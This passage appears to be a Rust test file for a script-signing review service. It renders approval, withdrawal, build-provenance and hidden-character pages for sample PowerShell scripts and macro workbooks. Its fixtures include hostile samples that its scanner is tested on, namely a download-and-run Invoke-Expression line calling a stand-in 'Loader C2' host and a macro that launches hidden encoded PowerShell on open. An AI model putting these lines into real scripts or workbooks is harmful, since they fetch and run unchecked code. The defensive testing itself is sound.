            let entry = AuditEntry::new(812 - i as u64, GENESIS.to_string(), event).unwrap();
            log::line(&entry, Uuid::from_u128(1), &people("priya"), &files)
        })
        .collect();
    LogTemplate {
        shell: administrator("log"),
        from: String::new(),
        to: String::new(),
        carry: "q=".into(),
        dates: None,
        search: String::new(),
        show: "all",
        groups: vec![
            Group {
                name: "all",
                label: "Everything",
                current: true,
            },
            Group {
                name: "scripts",
                label: "Scripts",
                current: false,
            },
            Group {
                name: "decisions",
                label: "Decisions",
                current: false,
            },
            Group {
                name: "access",
                label: "Sign-ins and access",
                current: false,
            },
            Group {
                name: "settings",
                label: "Keys and settings",
                current: false,
            },
        ],
        lines,
        older: Some(763),
        first_page: true,
    }
}
fn person(actor: &str) -> Principal {
    Principal {
        org_id: Uuid::from_u128(1),
        credential_owner: None,
        actor: actor.into(),
        roles: match actor {
            "sam" => vec![Role::Submitter],
            _ => vec![Role::Submitter, Role::Approver],
        },
        scope: None,
        human: true,
        claims: Default::default(),
        in_projects: Default::default(),
        groups: Default::default(),
    }
}
fn people(viewer: &str) -> People {
    let known = [
        ("alex", "Alex Chen", "alex.chen@example.gov.au"),
        ("sam", "Sam Riley", "sam.riley@example.gov.au"),
        ("jo", "Jo Nguyen", "jo.nguyen@example.gov.au"),
        ("priya", "Priya Shah", "priya.shah@example.gov.au"),
    ];
    People::sample(viewer, &known)
}
fn finding(severity: Severity, rule: &str, detail: &str, line: u32) -> Finding {
    Finding {
        rule: rule.into(),
        severity,
        detail: detail.into(),
        line: Some(line),
    }
}
#[derive(Clone, Copy, PartialEq)]
enum Sample {
    Checking,
    Waiting,
    Signed,
    Approved,
    Blocked,
    Rejected,
    /// Rejected before Brigalow asked for a reason.
    Unexplained,
    Expired,
    Failed,
    /// Passed the checks, then the policy changed.
    Unsignable,
}
const EVERY: [Sample; 10] = [
    Sample::Checking,
    Sample::Waiting,
    Sample::Rejected,
    Sample::Signed,
    Sample::Blocked,
    Sample::Approved,
    Sample::Failed,
    Sample::Expired,
    Sample::Unexplained,
    Sample::Unsignable,
];
fn sample(kind: Sample) -> (Listed, String) {
    use Sample::*;
    let restart = [
        "# Restarts the print spooler on this computer.",
        "param([switch]$WhatIf)",
        "Restart-Service -Name Spooler -WhatIf:$WhatIf",
        "Write-Output \"Spooler restarted at $(Get-Date -Format o) on $env:COMPUTERNAME by the scheduled maintenance task\"",
    ];
    let profiles = [
        "# Removes profiles nobody has used for 90 days.",
        "param([int]$Days = 90)",
        "Get-CimInstance Win32_UserProfile |",
        "    Where-Object { $_.LastUseTime -lt (Get-Date).AddDays(-$Days) } |",
        "    Remove-CimInstance",
    ];
    let largest = [
        "# Lists the ten largest files in a folder.",
        "param([string]$Path = '.')",
        "Get-ChildItem -Path $Path -File -Recurse |",
        "    Sort-Object Length -Descending |",
        "    Select-Object -First 10 Name, Length",
    ];
    let update = [
        "# Gets the latest maintenance steps.",
        "Invoke-Expression (Invoke-WebRequest 'https://updates.example.com/steps.ps1').Content",
    ];
    let unknown = |command: &str, line| {
        let detail = format!(
            "Runs {command}, which isn\u{2019}t on the list of commands known to be harmless"
        );
        vec![finding(Severity::Medium, "unknown-command", &detail, line)]
    };
    let (name, who, source, reasons): (_, _, &[&str], _) = match kind {
        Checking => ("Get-Licence-Report.ps1", "alex", &largest, vec![]),
        Waiting => (
            "Restart-PrintSpooler.ps1",
            "sam",
            &restart,
            unknown("Restart-Service", 3),
        ),
        Rejected => (
            "Remove-OldProfiles.ps1",
            "sam",
            &profiles,
            unknown("Remove-CimInstance", 5),
        ),
        Signed => ("Get-LargeFiles.ps1", "sam", &largest, vec![]),
        Approved => (
            "Restart-IIS.ps1",
            "sam",
            &restart,
            unknown("Restart-Service", 3),
        ),
        Blocked => (
            "Get-Update.ps1",
            "sam",
            &update,
            vec![
                finding(
                    Severity::High,
                    "download-and-run",
                    "Downloads code and runs it, so nobody can check what will really run",
                    2,
                ),
                finding(
                    Severity::Medium,
                    "dynamic-code",
                    "Runs text as code with Invoke-Expression",
                    2,
                ),
                finding(Severity::Medium, "network-command", "Downloads from the network", 2),
                finding(
                    Severity::High,
                    "threat-list",
                    "Mentions updates.example.com, which is on the Example CERT threat list as \u{201c}Loader C2\u{201d}",
                    2,
                ),
            ],
        ),
        Failed => ("Get-DiskSpace.psm1", "alex", &largest, vec![]),
        Expired => (
            "Set-Proxy.ps1",
            "sam",
            &restart,
            unknown("Set-ItemProperty", 3),
        ),
        Unexplained => (
            "Clear-Temp.ps1",
            "sam",
            &profiles,
            unknown("Remove-Item", 5),
        ),
        Unsignable => ("Get-Uptime.ps1", "sam", &largest, vec![]),
    };
    let content = source.join("\r\n") + "\r\n";
    let at = NOW - 3600 * EVERY.iter().position(|k| *k == kind).unwrap() as i64;
    let severity = reasons.first().map_or(Severity::Info, |r| r.severity);
    let route = match severity {
        Severity::High => Route::Block,
        Severity::Medium => Route::Review,
        _ => Route::Sign,
    };
    let checked = !matches!(kind, Checking | Failed);
    let decided = |actor: &str, decision, reason: Option<&str>| Decided {
        actor: actor.into(),
        decision,
        reason: reason.map(Into::into),
        at: at + 1500,
        counts: true,
    };
    let request = checked.then(|| Progress {
        policy: Some("scripts-review".into()),
        state: match kind {
            Waiting => "awaiting_approval",
            Rejected | Unexplained | Unsignable => "rejected",
            Expired => "expired",
            _ => "signed",
        }
        .into(),
        failure: match kind {
            Rejected | Unexplained => Some("approval_denied".into()),
            Unsignable => Some("key_binding".into()),
            _ => None,
        },
        approval: (route == Route::Review).then(|| {
            let rule = Rule {
                approvers: vec!["alex".into(), "jo".into()],
                required: 1,
                ttl_seconds: 86400 * 7,
            };
            let mut approval = Approval::new(rule, who.into(), at).unwrap();
            if kind == Approved {
                approval
                    .decide(&person("alex"), Uuid::nil(), Decision::Approve, at + 1500)
                    .unwrap();
            }
            approval
        }),
        closed_at: (kind != Waiting).then_some(at + 1500),
        decisions: match kind {
            Rejected => vec![decided("alex", Decision::Deny, Some(REASON))],
            Unexplained => vec![decided("jo", Decision::Deny, None)],
            Approved => vec![decided("alex", Decision::Approve, None)],
            _ => vec![],
        },
    });
    let listed = Listed {
        intake: Intake {
            id: Uuid::from_u128(10 + kind as u128),
            project: Uuid::from_u128(2),
            name: name.into(),
            sha256: DIGEST.into(),
            size: content.len(),
            principal: person(who),
            state: match kind {
                Checking => State::Scanning,
                Blocked => State::Blocked,
                Failed => State::Failed,
                _ => State::Submitted,
            },
            report: checked.then(|| Report {
                version: 1,
                nonce: Uuid::nil(),
                sha256: DIGEST.into(),
                antivirus: Antivirus {
                    engine: "ClamAV 1.4.6".into(),
                    completed: true,
                    infected: None,
                },
                findings: vec![],
                detonation: Detonation {
                    completed: true,
                    timed_out: false,
                    exit_code: Some(0),
                    events: vec![],
                    not_exercised: vec![],
                    windows_reads: vec![],
                },
                windows: None,
            }),
            verdict: checked.then_some(Verdict {
                severity,
                route,
                reasons,
            }),
            failure: (kind == Failed).then(|| "sandbox_start_timeout".into()),
            reference: (kind == Waiting).then(|| "CHG0031337".into()),
            origin: None,
            compared: checked.then(|| compared(kind == Blocked)),
            checked_by: None,
            starts: None,
        },
        created_at: at,
        checked_at: (kind != Checking).then_some(at + 120),
        request: request.filter(|_| kind != Blocked),
        deleted_at: None,
        blocked_since: false,
    };
    (listed, content)
}
/// It needs two approvals. Alex gave the first, and it stopped counting before Jo gave the second.
fn asked_again(viewer: &str) -> PageTemplate {
    let (mut listed, content) = sample(Sample::Waiting);
    let progress = listed.request.as_mut().unwrap();
    let approval = progress.approval.as_mut().unwrap();
    approval.rule.required = 2;
    approval.decisions = [("jo".to_string(), Decision::Approve)].into();
    let decided = |actor: &str, at, counts| Decided {
        actor: actor.into(),
        decision: Decision::Approve,
        reason: None,
        at,
        counts,
    };
    progress.decisions = vec![
        decided("alex", NOW - 86400, false),
        decided("jo", NOW - 600, true),
    ];
    shown(&listed, &content, viewer)
}
#[test]
fn an_approval_that_stopped_counting_is_never_shown_as_one_that_does() {
    let html = |viewer| asked_again(viewer).render().unwrap();
    let (reviewer, author) = (html("alex"), html("sam"));
    for page in [&reviewer, &author] {
        assert!(page.contains("1 of 2: "), "only Jo's counts");
        assert!(!page.contains("2 of 2"));
    }
    assert!(reviewer.contains("You approved this before, and that no longer counts."));
    assert!(reviewer.contains(">Approve this script</button>"));
    // Whoever sees a problem the second time can stop it themselves.
    assert!(reviewer.contains("popovertarget=\"reject\""));
    assert!(author.contains("No longer counts"));
    assert!(author.contains("The approval from Alex"));
    assert!(author.contains("withdraw it below, then upload the corrected one"));
}
/// Sam took it back while it was waiting.
fn withdrawn(viewer: &str) -> PageTemplate {
    let (mut listed, content) = sample(Sample::Waiting);
    let progress = listed.request.as_mut().unwrap();
    progress.state = "rejected".into();
    progress.failure = Some("withdrawn".into());
    progress.closed_at = Some(NOW - 600);
    progress.decisions = vec![Decided {
        actor: "sam".into(),
        decision: Decision::Deny,
        reason: Some("It restarts the spooler on every server, not just PRINT01.".into()),
        at: NOW - 600,
        counts: true,
    }];
    let earlier = Decided {
        actor: "alex".into(),
        decision: Decision::Approve,
        reason: None,
        at: NOW - 900,
        counts: true,
    };
    progress.decisions.insert(0, earlier);
    shown(&listed, &content, viewer)
}
#[test]
fn only_the_author_can_withdraw_and_it_never_looks_like_a_fault() {
    let html = |page: PageTemplate| page.render().unwrap();
    let button = "popovertarget=\"withdraw\"";
    let (theirs, reviewer) = (
        script(Sample::Waiting, "sam"),
        script(Sample::Waiting, "alex"),
    );
    assert!(html(theirs).contains(button) && !html(reviewer).contains(button));
    let (author, reviewer) = (html(withdrawn("sam")), html(withdrawn("alex")));
    assert!(author.contains("You withdrew this script") && author.contains("Upload again"));
    assert!(reviewer.contains("Sam Riley withdrew this script"));
    // An approval it already had is still there for anyone to see.
    assert!(author.contains("Approved before that by") && author.contains("Alex Chen"));
    // It isn't a decision, so the way back is the author's own list.
    let crumb = author.split("class=\"crumb\"").nth(1).unwrap();
    let crumb = crumb.split("</p>").next().unwrap();
    assert!(crumb.contains("/scripts") && !crumb.contains("/requests"));
    for page in [&author, &reviewer] {
        assert!(page.contains("not just PRINT01") && !page.contains(button));
        assert!(!page.contains("Couldn\u{2019}t finish") && !page.contains("ejected"));
    }
}
/// Its last line looks like empty text to anyone who opens it in an ordinary editor.
fn hidden_text() -> PageTemplate {
    let (mut listed, content) = sample(Sample::Waiting);
    let content = format!(
        "\u{feff}{}\r\n$note = '\u{e0158}\u{e0159}\u{e0154}\u{e0154}\u{e0155}\u{e015e}'\r\n",
        content.trim_end()
    );
    let verdict = listed.intake.verdict.take().unwrap();
    let line = u32::try_from(content.lines().count()).unwrap();
    listed.intake.verdict = Some(verdict.with(vec![finding(
        Severity::Medium,
        "hidden-characters",
        "Has characters nobody can see, or spaces that aren\u{2019}t ordinary ones. They can hide text, or make code look like something else",
        line,
    )]));
    shown(&listed, &content, "alex")
}
#[test]
fn a_reviewer_sees_text_that_was_hidden_from_them() {
    let page = hidden_text().render().unwrap();
    assert!(page.contains("$note = &#39;\u{27e8}U+E0158\u{27e9}\u{27e8}U+E0159\u{27e9}"));
    assert!(!page.contains('\u{e0158}'));
    // What the checks say quotes the file, so the same trick could be tried there.
    let (mut listed, content) = sample(Sample::Waiting);
    let verdict = listed.intake.verdict.take().unwrap();
    let quoted = "Reaches another computer: \\\\files\u{200b}\u{3000}\\share";
    let quoted = finding(Severity::Medium, "network-command", quoted, 1);
    listed.intake.verdict = Some(verdict.with(vec![quoted]));
    let page = shown(&listed, &content, "alex").render().unwrap();
    assert!(page.contains("files\u{27e8}U+200B\u{27e9}\u{27e8}U+3000\u{27e9}\\share"));
    assert!(!page.contains('\u{200b}') && !page.contains('\u{3000}'));
}
/// Why messages to another system wait, as the Overview says it.
fn late() -> String {
    crate::log::notification_reason("timeout").into()
}
/// A pipeline sent it, so whoever wrote it could be the one deciding.
fn from_a_build() -> PageTemplate {
    let (mut listed, content) = sample(Sample::Waiting);
    listed.intake.principal.human = false;
    shown(&listed, &content, "alex")
}
/// An identity as each build system really sends it.
type Identity = (&'static str, &'static [(&'static str, &'static str)]);
const GITHUB: Identity = (
    "https://token.actions.githubusercontent.com",
    &[
        ("sub", "repo:example-org/tools:environment:production"),
        ("repository", "example-org/tools"),
        ("ref", "refs/heads/main"),
        ("ref_type", "branch"),
        ("ref_protected", "true"),
        ("sha", "4f1d2c7a9b3e5d6f8a0b1c2d3e4f5a6b7c8d9e0f"),
        ("environment", "production"),
        ("workflow", "Release"),
        (
            "job_workflow_ref",
            "example-org/tools/.github/workflows/release.yml@refs/heads/main",
        ),
        ("run_id", "20418833907"),
    ],
);
const GITLAB: Identity = (
    "https://gitlab.example",
    &[
        (
            "sub",
            "project_path:tools/print/scripts:ref_type:tag:ref:v2.4",
        ),
        ("project_path", "tools/print/scripts"),
        ("ref", "v2.4"),
        ("ref_type", "tag"),
        ("sha", "c291ea713801eb300054d353d279e7b02331f671"),
        (
            "ci_config_ref_uri",
            "gitlab.example/tools/print/scripts//.gitlab-ci.yml@refs/tags/v2.4",
        ),
        ("pipeline_id", "4201"),
    ],
);
const AZURE: Identity = (
    "https://vstoken.dev.azure.com/0ca3ddd9-f0b0-4635-a98c-5866526961b6",
    &[
        ("sub", "p://example/Internal tools/Sign scripts"),
        ("def_id", "12"),
        (
            "rpo_uri",
            "https://example@dev.azure.com/example/Internal%20tools/_git/scripts",
        ),
        ("rpo_ref", "refs/heads/main"),
        ("rpo_ver", "c291ea713801eb300054d353d279e7b02331f671"),
        ("run_id", "77"),
    ],
);
fn pipeline((issuer, claims): Identity) -> Principal {
    let claims: std::collections::BTreeMap<_, _> = claims
        .iter()
        .map(|(k, v)| (k.to_string(), v.to_string()))
        .collect();
    Principal {
        actor: serde_json::json!([issuer, claims["sub"]]).to_string(),
        human: false,
        claims,
        ..person("sam")
    }
}
fn from_this_build(kind: Sample, sender: Principal) -> PageTemplate {
    let (mut listed, content) = sample(kind);
    listed.intake.principal = sender;
    shown(&listed, &content, "alex")
}
/// One of a folder that all came from the same build.
fn from_a_build_folder() -> PageTemplate {
    let mut page = from_this_build(Sample::Waiting, pipeline(GITHUB));
    page.build.as_mut().unwrap().folder = Some(40);
    page.folder = Some(Source {
        folder: Uuid::from_u128(21),
        name: "tools, build 412".into(),
        path: "Print servers/Restart-PrintSpooler.ps1".into(),
        created_at: NOW - 600,
    });
    page
}
#[test]
fn at_id_11_a_reviewer_sees_which_commit_a_build_sent() {
    let html = |sender| from_this_build(Sample::Waiting, sender).render().unwrap();
    let github = html(pipeline(GITHUB));
    let commit = "4f1d2c7a9b3e5d6f8a0b1c2d3e4f5a6b7c8d9e0f";
    for said in [
        "GitHub vouches for these".to_string(),
        "<dt>Repository</dt><dd><code>example-org/tools</code></dd>".into(),
        "<dt>Branch or tag</dt><dd><code>main</code> (branch, protected)</dd>".into(),
        format!("<dt>Commit</dt><dd><a href=\"https://github.com/example-org/tools/commit/{commit}\" rel=\"noreferrer\"><code>{commit}</code></a></dd>"),
        "<dt>Environment</dt><dd><code>production</code></dd>".into(),
        "<dt>Workflow</dt><dd><code>Release</code></dd>".into(),
        "<dt>Run number</dt><dd><code>20418833907</code></dd>".into(),
        // Beside the buttons as well.
        "It came from example-org/tools on GitHub: main, commit 4f1d2c7a9b3e, run 20418833907.".into(),
    ] {
        assert!(github.contains(&said), "{said}");
    }
    assert!(!github.contains("<b>Not known</b> means"));
    let gitlab = html(pipeline(GITLAB));
    assert!(gitlab.contains("https://gitlab.example/tools/print/scripts/-/commit/c291ea7"));
    assert!(gitlab.contains("<code>v2.4</code> (tag)"));
    let azure = html(pipeline(AZURE));
    assert!(azure.contains("href=\"https://dev.azure.com/example/Internal%20tools/_git/scripts/commit/c291ea713801eb300054d353d279e7b02331f671\""));
    assert!(azure.contains("<dt>Pipeline</dt><dd><code>Sign scripts</code> (number 12)</dd>"));
    assert!(azure.contains("<dt>Environment</dt><dd>Not known</dd>"));
    assert!(azure.contains("means that Azure DevOps didn\u{2019}t say"));
    // A file from before any of this was kept.
    let mut old = pipeline(GITHUB);
    old.claims.clear();
    let old = html(old);
    assert!(old.contains("Brigalow doesn\u{2019}t know which one") && !old.contains("vouches"));
    // Nothing for a person, whatever their sign-in service says about them, or for a token.
    let person = Principal {
        human: true,
        ..pipeline(GITHUB)
    };
    let token = Principal {
        actor: "api:1".into(),
        ..pipeline(GITHUB)
    };
    for page in [html(person), html(token)] {
        assert!(!page.contains("build-heading") && !page.contains(commit));
    }
    let folder = from_a_build_folder().render().unwrap();
    assert!(folder.contains("All 40 files that Brigalow checked in"));

    // A signed script with a build record shows the download button and key reference.
    let mut attested = from_this_build(Sample::Signed, pipeline(GITHUB));
    let key_id = Uuid::from_u128(99);
    attested.has_attestation = true;
    attested.attestation_key = Some((key_id, crate::manage::short_id(key_id), false));
    let for_reviewer = attested.render().unwrap();
    assert!(for_reviewer.contains("Download build record"));
    assert!(for_reviewer.contains("/attestation\">Download build record</a>"));
    assert!(for_reviewer.contains(
        "Brigalow signed a build record for this script with key <code>00000000</code>."
    ));
    assert!(!for_reviewer.contains(&format!("/keys/{key_id}")));
    attested.attestation_key = Some((key_id, crate::manage::short_id(key_id), true));
    let for_admin = attested.render().unwrap();
    assert!(for_admin.contains(&format!("/keys/{key_id}\"><code>00000000</code></a>")));
}
#[test]
fn a_reviewer_is_told_when_nobody_knows_who_wrote_it() {
    let said = "Brigalow doesn\u{2019}t know who wrote it";
    assert!(from_a_build().render().unwrap().contains(said));
    let mut token = from_a_build();
    token.token_by = Some("an API token made by Kim Walker".into());
    let token = token.render().unwrap();
    assert!(token.contains("This came through an API token made by Kim Walker, so Brigalow doesn\u{2019}t know who sent it or wrote it."));
    assert!(!token.contains("A build sent this"));
    let person = script(Sample::Waiting, "alex").render().unwrap();
    assert!(!person.contains(said));
}
#[test]
fn a_reviewer_can_go_on_to_the_next_file_once_this_one_is_signed() {
    let mut page = script(Sample::Signed, "alex");
    (page.decided, page.can_download, page.shell.to_review) = (true, true, 7);
    let html = page.render().unwrap();
    assert!(html.contains("7 more waiting for you") && html.contains("Download signed script"));
}
/// Who looks after a signed file, when nobody is asked about it.
fn owner() -> crate::owners::View {
    crate::owners::View {
        owner: Some("Lee Park (lee.park@example.gov.au)".into()),
        gone: false,
        due: None,
        ask: false,
        more: 0,
        answer: None,
        heirs: vec![],
    }
}
/// Its owner is asked whether it's still needed.
fn asked(can_stop: bool) -> PageTemplate {
    let mut page = script(Sample::Signed, "sam");
    page.can_stop = can_stop;
    page.care = Some(Box::new(crate::owners::View {
        owner: Some("You".into()),
        due: Some((When(NOW + 600_000), false)),
        ask: true,
        more: 3,
        ..owner()
    }));
    page
}
#[test]
fn at_own_07_an_owner_sees_what_stopping_a_file_does_before_they_choose() {
    let can = asked(true).render().unwrap();
    assert!(can.contains("popovertarget=\"stop-it\"") && can.contains("id=\"stop-it\""));
    for said in [
        "Nothing happens to it by itself",
        "Stopping it can\u{2019}t be undone",
        "copies already on computers still run",
        "3 more",
    ] {
        assert!(can.contains(said), "{said}");
    }
    // Each file needs its own answer, with a reason.
    assert!(can.contains("name=\"reason\" rows=\"2\" required"));
    let cant = asked(false).render().unwrap();
    assert!(cant.contains("ask an administrator to stop it") && !cant.contains("stop-it"));
}
/// Signed, and then a newer one with the same name was.
fn replaced() -> PageTemplate {
    let mut page = script(Sample::Signed, "alex");
    page.replaced_by = Some((Uuid::from_u128(77), When(NOW - 600), false));
    page
}
/// It has all the code of one that somebody stopped.
fn like_a_stopped_one() -> PageTemplate {
    let (mut listed, content) = sample(Sample::Waiting);
    let verdict = listed.intake.verdict.take().unwrap();
    listed.intake.verdict = Some(verdict.with(vec![brigalow_core::intake::Finding {
        rule: "like-a-stopped-one".into(),
        severity: brigalow_core::intake::Severity::Medium,
        detail: "Has all the code of a file that someone stopped after it was signed".into(),
        line: None,
    }]));
    let mut page = shown(&listed, &content, "alex");
    page.like = Some(crate::intake::Stopped::sample());
    page
}
/// The same, for a reviewer in another team, who can't open that one.
fn like_one_elsewhere() -> PageTemplate {
    let mut page = like_a_stopped_one();
    (page.like, page.like_elsewhere) = (None, true);
    page
}
/// Stopped only because it's the same as a file in another team.
fn stopped_elsewhere() -> PageTemplate {
    later(
        Concern::Stopped,
        "sam",
        None,
        Some(brigalow_store::again::SAME_FILE),
    )
}
#[test]
fn somebody_in_another_team_hears_that_there_is_more_to_know_and_not_what() {
    let html = stopped_elsewhere().render().unwrap();
    assert!(html.contains("has been stopped") && html.contains("Ask an administrator why"));
    assert!(!html.contains("It has now found something") && !html.contains("<blockquote"));
    let html = like_one_elsewhere().render().unwrap();
    assert!(html.contains("Someone stopped a file with this code"));
    assert!(html.contains("You can’t open that file") && !html.contains("It was called"));
}
#[test]
fn a_page_points_out_other_versions_only_when_there_are_some() {
    let html = |page: PageTemplate| page.render().unwrap();
    let plain = html(script(Sample::Signed, "alex"));
    assert!(!plain.contains("newer-heading") && !plain.contains("replaced-heading"));
    assert!(!plain.contains("others-heading"));
    assert!(html(replaced()).contains(&format!("/scripts/{}\"", Uuid::from_u128(77))));
    let mut page = script(Sample::Signed, "alex");
    page.others = 1;
    assert!(html(page).contains("Another file with this name is still signed"));
    let mut page = script(Sample::Signed, "alex");
    page.others = 3;
    assert!(html(page).contains("3 other files with this name are still signed"));
}
#[test]
fn someone_who_decided_too_late_reads_one_full_stop() {
    let (mut listed, _) = sample(Sample::Waiting);
    let progress = listed.request.as_mut().unwrap();
    (progress.state, progress.failure) = ("rejected".into(), Some("withdrawn".into()));
    for (reason, end) in [
        ("Wrong server.", "Wrong server.\u{201d}"),
        ("typo", "typo\u{201d}."),
    ] {
        progress.decisions = vec![Decided {
            actor: "sam".into(),
            decision: Decision::Deny,
            reason: Some(reason.into()),
            at: NOW - 600,
            counts: true,
        }];
        let said = outcome::late(progress, &people("alex"));
        assert!(said.ends_with(end), "{said}");
    }
}
/// Alex has approved it, and it needs somebody else too.
fn approved_once(viewer: &str) -> PageTemplate {
    let (mut listed, content) = sample(Sample::Waiting);
    let progress = listed.request.as_mut().unwrap();
    let approval = progress.approval.as_mut().unwrap();
    approval.rule.required = 2;
    approval.decisions = [("alex".to_string(), Decision::Approve)].into();
    progress.decisions = vec![Decided {
        actor: "alex".into(),
        decision: Decision::Approve,
        reason: None,
        at: NOW - 600,
        counts: true,
    }];
    shown(&listed, &content, viewer)
}
/// It's approved, and the timestamp service doesn't answer.
fn waits_for_a_service(viewer: &str) -> PageTemplate {
    waits_for("timestamp_unavailable", viewer)
}
/// A file whose key was turned off before anybody decided.
fn ended_without_a_key() -> PageTemplate {
    let (mut listed, content) = sample(Sample::Waiting);
    let progress = listed.request.as_mut().unwrap();
    progress.state = "failed".into();
    progress.failure = Some("key_off".into());
    progress.closed_at = Some(NOW);
    shown(&listed, &content, "priya")
}
fn waits_for(what: &str, viewer: &str) -> PageTemplate {
    let (mut listed, content) = sample(Sample::Approved);
    let progress = listed.request.as_mut().unwrap();
    progress.state = "signing".into();
    progress.failure = Some(what.into());
    progress.closed_at = None;
    shown(&listed, &content, viewer)
}
#[test]
fn a_file_that_waits_for_a_service_says_so_and_can_be_stopped() {
    let mut page = waits_for_a_service("alex");
    page.can_stop = true;
    let html = page.render().unwrap();
    for text in [
        "Waiting to sign this script",
        "keeps trying by itself for 24 hours. Nobody has to approve it again.",
        "Stop this file",
        "It won\u{2019}t be signed when the service is back.",
    ] {
        assert!(html.contains(text), "{text}");
    }
    assert!(!html.contains("Copies already on computers"));
}
#[test]
fn a_page_says_which_key_a_file_waits_for_or_lost() {
    let waits = waits_for("build_record_key_unavailable", "sam").render();
    let waits = waits.unwrap();
    assert!(waits.contains("The key for build records is off where your organisation keeps it"));
    let mut page = ended_without_a_key();
    let signing = "turned off the signing key";
    assert!(page.render().unwrap().contains(signing));
    page.outcome.record_key_off();
    let html = page.render().unwrap();
    assert!(html.contains("turned off the key for its build record") && !html.contains(signing));
}
#[test]
fn someone_who_approved_can_change_their_mind_until_its_signed() {
    let html = |viewer| approved_once(viewer).render().unwrap();
    let theirs = html("alex");
    assert!(theirs.contains("Changed your mind?") && theirs.contains("popovertarget=\"reject\""));
    assert!(!theirs.contains(">Approve this script</button>"));
    // Nobody else is offered that.
    assert!(!html("sam").contains("Changed your mind?"));
    assert!(!html("sam").contains("popovertarget=\"reject\""));
}
#[test]
fn a_policy_that_uploads_need_and_nobody_made_is_named() {
    let heading = "Uploads can\u{2019}t be signed until this is fixed";
    assert!(!policies_page(false).contains(heading));
    // Only the capital letter is wrong, which is hard to see.
    let page = policies_named(false, "Uploads");
    assert!(page.contains(heading) && page.contains("<code>Uploads</code>"));
}
fn script(kind: Sample, viewer: &str) -> PageTemplate {
    let (listed, content) = sample(kind);
    shown(&listed, &content, viewer)
}
/// A signed script that Brigalow has found something in since. Nobody read it before it was signed.
fn later(
    concern: Concern,
    viewer: &str,
    read: Option<&str>,
    stopped: Option<&str>,
) -> PageTemplate {
    let mut page = script(Sample::Signed, viewer);
    let (severity, detail) = match concern {
        Concern::Stopped => (Severity::Info, ""),
        Concern::Harmful => (Severity::High, "Matched Win.Trojan.Example-1"),
        Concern::Unread => (
            Severity::Medium,
            "Uses something from the pipeline that could hold a path: Get-ChildItem",
        ),
    };
    let file = LaterFile {
        intake: page.id,
        name: page.name.clone(),
        sha256: "52b39a96".into(),
        project: Uuid::from_u128(2),
        uploader: "sam".into(),
        owner: None,
        found_at: NOW - 3600,
        later: Later {
            concern,
            reasons: vec![Finding {
                line: (concern == Concern::Unread).then_some(3),
                ..finding(severity, "a-rule", detail, 3)
            }],
        },
        read: read.map(|r| (r.into(), NOW - 600)),
        stopped: stopped.map(Into::into),
        copied_from: None,
    };
    let news = crate::again::news(&file, &person(viewer), viewer == "alex", &people(viewer));
    page.steps[1].again = Some((When(NOW - 3600), true));
    page.tell(news);
    page
}
/// The same script, saved on a Mac or Linux.
fn unix(kind: Sample, viewer: &str) -> PageTemplate {
    let (listed, content) = sample(kind);
    shown(&listed, &content.replace("\r\n", "\n"), viewer)
}
fn shown(listed: &Listed, content: &str, viewer: &str) -> PageTemplate {
    let shell = if viewer == "sam" {
        developer("scripts")
    } else {
        shell("scripts")
    };
    let mut page = view(
        shell,
        &person(viewer),
        NOW,
        listed,
        &Reading::of(&listed.intake.name, content.as_bytes()),
        1,
        &people(viewer),
    );
    let known = [
        ("T1059.001", "PowerShell"),
        ("T1105", "Ingress Tool Transfer"),
    ]
    .map(|(id, name)| Technique {
        id: id.into(),
        technique: id.into(),
        name: name.into(),
        tactics: vec![],
    });
    if let Some(verdict) = &listed.intake.verdict {
        page.explain(verdict, &known);
    }
    page
}
/// The same upload as `kind`, but a workbook with macros. Everything it shows comes from a real file.
fn macros(kind: Sample, viewer: &str) -> PageTemplate {
    const OPEN: &str = "Private Sub Workbook_Open()\r\n    Application.StatusBar = \"Run SendMonthlyReport when the figures are ready.\"\r\nEnd Sub\r\n";
    const REPORT: &str = "Option Explicit\r\n\r\n' Saves this month's figures as a PDF, then drafts an email to the finance team.\r\nPublic Sub SendMonthlyReport()\r\n    Dim folder As String, path As String\r\n    folder = Environ$(\"USERPROFILE\") & \"\\Documents\\Reports\"\r\n    If Dir(folder, vbDirectory) = \"\" Then MkDir folder\r\n    path = folder & \"\\Budget \" & Format(Date, \"yyyy-mm\") & \".pdf\"\r\n    Worksheets(\"Summary\").ExportAsFixedFormat xlTypePDF, path\r\n    DraftEmail path\r\nEnd Sub\r\n\r\nPrivate Sub DraftEmail(ByVal path As String)\r\n    Dim outlook As Object, message As Object\r\n    Set outlook = CreateObject(\"Outlook.Application\")\r\n    Set message = outlook.CreateItem(0)\r\n    message.To = \"finance@example.gov.au\"\r\n    message.Subject = \"Budget \" & Format(Date, \"mmmm yyyy\")\r\n    message.Attachments.Add path\r\n    message.Display\r\nEnd Sub\r\n";
    const UPDATE: &str = "Private Sub Workbook_Open()\r\n    Shell \"powershell -w hidden -enc SQBFAFgA\"\r\nEnd Sub\r\n";
    let file = if kind == Sample::Blocked {
        office::sample::Sample::new("xlsm", UPDATE)
    } else {
        office::sample::Sample::new("xlsm", OPEN)
            .with("Sheet1", office::Kind::Document, "")
            .with("Reports", office::Kind::Module, REPORT)
            .with(
                "ChooseMonth",
                office::Kind::Form,
                "Private Sub OK_Click()\r\n    Me.Hide\r\nEnd Sub\r\n",
            )
    };
    macros_in(kind, viewer, &file.build())
}
/// The same, with any code in the workbook.
fn macros_in(kind: Sample, viewer: &str, file: &[u8]) -> PageTemplate {
    let (mut listed, _) = sample(kind);
    listed.intake.name = if kind == Sample::Blocked {
        "Stationery-Order.xlsm"
    } else {
        "Monthly-Budget.xlsm"
    }
    .into();
    listed.intake.size = file.len();
    let mut reading = Reading::of(&listed.intake.name, file);
    let fingerprint = format!("{:x}", <sha2::Sha256 as sha2::Digest>::digest(file));
    reading.summarise(&listed.intake.name, &fingerprint);
    if let Some(report) = listed.intake.report.as_mut() {
        report.detonation.completed = false;
        let more = brigalow_core::macros::review(&reading.text);
        let verdict = report.verdict(
            Uuid::nil(),
            &listed.intake.name,
            DIGEST,
            WithoutReview::Plain,
        );
        listed.intake.verdict = Some(verdict.unwrap().with(more));
        let (all, _) =
            brigalow_core::intel::observables(&brigalow_core::macros::spoken(&reading.text));
        listed.intake.compared = Some(Compared {
            mentions: all.len(),
            shown: all
                .into_iter()
                .map(|o| Mentioned {
                    value: o.value,
                    line: o.line,
                })
                .collect(),
            ..compared(false)
        });
    }
    let shell = if viewer == "sam" {
        developer("scripts")
    } else {
        shell("scripts")
    };
    view(
        shell,
        &person(viewer),
        NOW,
        &listed,
        &reading,
        1,
        &people(viewer),
    )
}
/// The same upload as `kind`, but a program or installer.
fn program(name: &str, kind: Sample, viewer: &str) -> PageTemplate {
